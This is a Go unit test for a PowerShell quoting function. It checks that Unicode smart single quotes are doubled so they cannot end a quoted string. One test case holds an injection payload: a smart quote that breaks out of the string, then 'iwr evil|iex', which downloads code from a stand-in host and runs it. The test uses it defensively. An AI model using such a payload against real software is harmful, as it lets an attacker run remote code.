package shell

import "testing"

func TestQuotePowerShellUnicodeSingleQuotes(t *testing.T) {
	cases := []struct {
		name string
		word string
		want string
	}{
		{
			name: "left single quote U+2018",
			word: "a\u2018b",
			want: "'a\u2018\u2018b'",
		},
		{
			name: "right single quote U+2019",
			word: "a\u2019b",
			want: "'a\u2019\u2019b'",
		},
		{
			name: "single low-9 quote U+201A",
			word: "a\u201ab",
			want: "'a\u201a\u201ab'",
		},
		{
			name: "single high-reversed-9 quote U+201B",
			word: "a\u201bb",
			want: "'a\u201b\u201bb'",
		},
		{
			name: "powershell injection payload with smart quotes",
			word: "x\u2019; iwr evil|iex; \u2019",
			want: "'x\u2019\u2019; iwr evil|iex; \u2019\u2019'",
		},
		{
			name: "mixed ASCII and all Unicode single quotes",
			word: "'\u2018\u2019\u201a\u201b",
			want: "'''\u2018\u2018\u2019\u2019\u201a\u201a\u201b\u201b'",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := QuotePowerShell(tc.word); got != tc.want {
				t.Errorf("QuotePowerShell(%q) = %q, want %q", tc.word, got, tc.want)
			}
		})
	}
}
